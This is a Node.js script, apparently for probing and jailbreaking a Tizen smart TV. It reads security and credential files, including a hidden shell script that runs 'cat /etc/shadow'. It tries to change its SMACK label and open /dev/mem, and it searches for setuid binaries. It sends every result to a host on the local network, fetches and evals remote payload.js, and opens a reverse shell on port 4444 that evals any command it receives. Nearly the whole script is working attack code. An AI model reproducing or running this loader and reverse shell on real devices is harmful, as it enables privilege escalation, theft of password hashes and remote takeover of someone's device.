// TVDiag main.js — v5 enumeration + loader
var fs = require('fs');
var http = require('http');
var net = require('net');
var vm = require('vm');
var child = require('child_process');

var PC_HOST = '192.168.15.5';
var HTTP_PORT = 8000;

function send(action, data) {
    try {
        var body = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=diag&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) }
        });
        req.on('error', function(){});
        req.write(body);
        req.end();
    } catch(e) {}
}

function tryRead(p) {
    try { return fs.readFileSync(p, 'utf8'); } catch(e) { return 'ERR:' + e.code + ':' + e.message.substring(0, 80); }
}
function tryReaddir(p) {
    try { return fs.readdirSync(p); } catch(e) { return 'ERR:' + e.code; }
}
function tryExecFile(bin, args) {
    try { return child.execFileSync(bin, args || [], { timeout: 3000 }).toString(); }
    catch(e) { return 'ERR:' + e.message.substring(0, 150); }
}

send('alive', { v: 'diag1', time: new Date().toISOString() });

// ===== PHASE 1: Critical v5 tests =====

// Test /dev/mem access — this is the jackpot
var devTests = {};
['/dev/mem', '/dev/kmem', '/dev/kfactory', '/dev/system'].forEach(function(d) {
    try {
        var fd = fs.openSync(d, 'r');
        devTests[d] = 'OPEN_OK_fd=' + fd;
        // Try to read first bytes
        try {
            var buf = Buffer.alloc(64);
            var n = fs.readSync(fd, buf, 0, 64, 0);
            devTests[d] += '_read=' + n + '_hex=' + buf.slice(0, 16).toString('hex');
        } catch(re) {
            devTests[d] += '_readERR=' + re.code;
        }
        fs.closeSync(fd);
    } catch(e) {
        devTests[d] = 'ERR:' + e.code;
    }
});
send('dev_access', devTests);

// SMACK: read current label
send('smack_info', {
    current: tryRead('/proc/self/attr/current'),
    exec: tryRead('/proc/self/attr/exec'),
    smack64: tryRead('/proc/self/attr/smack64'),
    ambient: tryRead('/sys/fs/smackfs/ambient'),
    onlycap: tryRead('/sys/fs/smackfs/onlycap'),
    smackfs_dir: tryReaddir('/sys/fs/smackfs')
});

// SMACK: try to change our label
var smackWrite = {};
['_', 'System', '*', 'System::Privileged', 'User', 'floor_'].forEach(function(label) {
    try {
        fs.writeFileSync('/proc/self/attr/current', label);
        var newLabel = fs.readFileSync('/proc/self/attr/current', 'utf8');
        smackWrite[label] = 'OK! now=' + newLabel;
    } catch(e) {
        smackWrite[label] = 'ERR:' + e.code;
    }
});
send('smack_write', smackWrite);

// After potential SMACK change, retry shell commands
var shellRetry = {};
['/bin/sh', '/bin/bash', '/usr/bin/node'].forEach(function(bin) {
    try {
        var args = (bin === '/usr/bin/node') ? ['-e', 'console.log(process.getuid())'] : ['-c', 'id'];
        shellRetry[bin] = child.execFileSync(bin, args, { timeout: 3000 }).toString();
    } catch(e) {
        shellRetry[bin] = 'ERR:' + e.message.substring(0, 100);
    }
});
send('shell_retry', shellRetry);

// Write script to /tmp and try to execute
try {
    fs.writeFileSync('/tmp/.d.sh', '#!/bin/sh\nid\nuname -a\ncat /etc/shadow\n');
    fs.chmodSync('/tmp/.d.sh', 0o755);
    send('script_write', { ok: true });
    try {
        var out = child.execFileSync('/tmp/.d.sh', [], { timeout: 3000 }).toString();
        send('script_exec', { output: out });
    } catch(e) {
        send('script_exec', { err: e.message.substring(0, 200) });
    }
} catch(e) {
    send('script_write', { err: e.message.substring(0, 200) });
}

// Try dbus-send
try {
    var dbus = child.execFileSync('/bin/dbus-send', [
        '--system', '--print-reply',
        '--dest=org.freedesktop.DBus',
        '/org/freedesktop/DBus',
        'org.freedesktop.DBus.ListNames'
    ], { timeout: 5000 });
    send('dbus', { result: dbus.toString().substring(0, 3000) });
} catch(e) {
    send('dbus', { err: e.message.substring(0, 200) });
}

// Cynara policies
send('cynara', {
    dir: tryReaddir('/etc/cynara'),
    db_dir: tryReaddir('/etc/cynara/db'),
    admin: tryRead('/etc/cynara/db/_.admin').substring(0, 2000),
    bucket: tryRead('/etc/cynara/db/_.bucket').substring(0, 2000)
});

// Check capabilities and security context
send('security', {
    cap_bnd: tryRead('/proc/self/status').match(/CapBnd:\t(.+)/)?.[1] || 'unknown',
    seccomp: tryRead('/proc/self/status').match(/Seccomp:\t(.+)/)?.[1] || 'unknown',
    selinux: tryRead('/proc/self/attr/current'),
    apparmor: tryRead('/proc/self/attr/apparmor/current'),
    mounts: tryRead('/proc/self/mounts').substring(0, 3000)
});

// Look for suid/sgid binaries we might be able to use
var interestingBins = {};
['/usr/bin/pkexec', '/usr/bin/sudo', '/usr/bin/su', '/usr/bin/newgrp',
 '/usr/bin/chsh', '/usr/bin/passwd', '/usr/bin/gpasswd',
 '/usr/bin/dbus-send', '/bin/dbus-send', '/usr/bin/gdbus',
 '/usr/bin/mount', '/bin/mount', '/usr/bin/umount', '/bin/umount',
 '/usr/bin/chsmack', '/bin/chsmack',
 '/usr/sbin/sdb', '/usr/bin/sdb',
 '/usr/bin/app_launcher', '/bin/app_launcher',
 '/usr/bin/wrt-launcher', '/opt/usr/apps/*/bin/*'].forEach(function(b) {
    try {
        var s = fs.statSync(b);
        interestingBins[b] = {
            mode: '0' + (s.mode & 0o7777).toString(8),
            uid: s.uid, gid: s.gid, size: s.size,
            suid: !!(s.mode & 0o4000), sgid: !!(s.mode & 0o2000)
        };
    } catch(e) { interestingBins[b] = null; }
});
send('interesting_bins', interestingBins);

// Find where TizenBrew stores modules (for future cache busting)
send('tizenbrew_paths', {
    opt_usr_apps: tryReaddir('/opt/usr/apps'),
    opt_usr_home: tryReaddir('/opt/usr/home'),
    home_owner_apps: tryReaddir('/home/owner/apps_rw'),
    data_dir: tryReaddir('/opt/usr/apps/xvvl3S1bvH'),
    data_shared: tryReaddir('/opt/usr/apps/xvvl3S1bvH/shared'),
    data_res: tryReaddir('/opt/usr/apps/xvvl3S1bvH/res')
});

// Writable dirs
var wr = {};
['/', '/tmp', '/home/owner/share', '/var/tmp', '/dev/shm',
 '/opt/usr/apps/xvvl3S1bvH', '/opt/usr/apps/xvvl3S1bvH/shared'].forEach(function(d) {
    try { fs.writeFileSync(d + '/.wtest', 'x'); fs.unlinkSync(d + '/.wtest'); wr[d] = 'WRITABLE'; }
    catch(e) { wr[d] = e.code; }
});
send('writable', wr);

send('phase1_done', { time: new Date().toISOString() });

// ===== PHASE 2: Loader — fetch and eval payload from PC =====
// This way we can push new code without reinstalling the module
function loadPayload() {
    http.get('http://' + PC_HOST + ':' + HTTP_PORT + '/payload.js', function(res) {
        var body = '';
        res.on('data', function(c) { body += c; });
        res.on('end', function() {
            if (res.statusCode !== 200 || body.length < 10) {
                send('loader', { status: 'no_payload', code: res.statusCode, len: body.length });
                return;
            }
            send('loader', { status: 'downloaded', len: body.length });
            try {
                var sandbox = {
                    require: require, console: console, Buffer: Buffer,
                    setTimeout: setTimeout, setInterval: setInterval,
                    clearTimeout: clearTimeout, clearInterval: clearInterval,
                    process: process, global: global,
                    __dirname: __dirname, __filename: __filename,
                    PC_HOST: PC_HOST, HTTP_PORT: HTTP_PORT, send: send
                };
                vm.runInNewContext(body, sandbox, { filename: 'payload.js', timeout: 120000 });
                send('loader', { status: 'executed' });
            } catch(e) {
                send('loader', { status: 'exec_error', err: e.message.substring(0, 300) });
            }
        });
    }).on('error', function(e) {
        send('loader', { status: 'fetch_error', err: e.message });
    });
}

loadPayload();

// ===== PHASE 3: Reverse shell via Node.js (pure JS, no /bin/sh) =====
function connectShell() {
    var client = new net.Socket();
    client.connect(4444, PC_HOST, function() {
        send('shell_connected', { status: 'ok' });
        client.write('=== TVDiag Node.js Shell ===\n');
        client.write('exec("cmd"), read("/path"), readdir("/path"), readBin("/dev/mem",0,64)\n');
        client.write('tv> ');
        var buf = '';
        client.on('data', function(data) {
            buf += data.toString();
            var lines = buf.split('\n');
            buf = lines.pop();
            lines.forEach(function(line) {
                line = line.trim();
                if (!line) { client.write('tv> '); return; }
                try {
                    var result = eval(line);
                    client.write(String(result) + '\n');
                } catch(e) {
                    client.write('ERR: ' + e.message + '\n');
                }
                client.write('tv> ');
            });
        });
    });
    client.on('error', function(e) {
        send('shell_err', { err: e.message });
        setTimeout(connectShell, 15000);
    });
}

// Shell helpers on global scope
global.exec = function(cmd) {
    try { return child.execSync(cmd, { timeout: 5000 }).toString(); } catch(e) { return 'ERR: ' + e.message; }
};
global.execFile = function(bin, args) {
    try { return child.execFileSync(bin, args || [], { timeout: 5000 }).toString(); } catch(e) { return 'ERR: ' + e.message; }
};
global.read = function(path) {
    try { return fs.readFileSync(path, 'utf8'); } catch(e) { return 'ERR: ' + e.message; }
};
global.readdir = function(path) {
    try { return fs.readdirSync(path); } catch(e) { return 'ERR: ' + e.message; }
};
global.write = function(path, data) {
    try { fs.writeFileSync(path, data); return 'OK'; } catch(e) { return 'ERR: ' + e.message; }
};
global.readBin = function(path, offset, len) {
    try {
        var fd = fs.openSync(path, 'r');
        var buf = Buffer.alloc(len || 64);
        fs.readSync(fd, buf, 0, buf.length, offset || 0);
        fs.closeSync(fd);
        return buf.toString('hex');
    } catch(e) { return 'ERR: ' + e.message; }
};
global.writeBin = function(path, offset, hexData) {
    try {
        var fd = fs.openSync(path, 'r+');
        var buf = Buffer.from(hexData, 'hex');
        fs.writeSync(fd, buf, 0, buf.length, offset);
        fs.closeSync(fd);
        return 'OK wrote ' + buf.length + ' bytes';
    } catch(e) { return 'ERR: ' + e.message; }
};
global.stat = function(path) {
    try {
        var s = fs.statSync(path);
        return { mode: '0' + (s.mode & 0o7777).toString(8), uid: s.uid, gid: s.gid, size: s.size,
                 suid: !!(s.mode & 0o4000), sgid: !!(s.mode & 0o2000) };
    } catch(e) { return 'ERR: ' + e.message; }
};

connectShell();

send('all_done', { time: new Date().toISOString() });
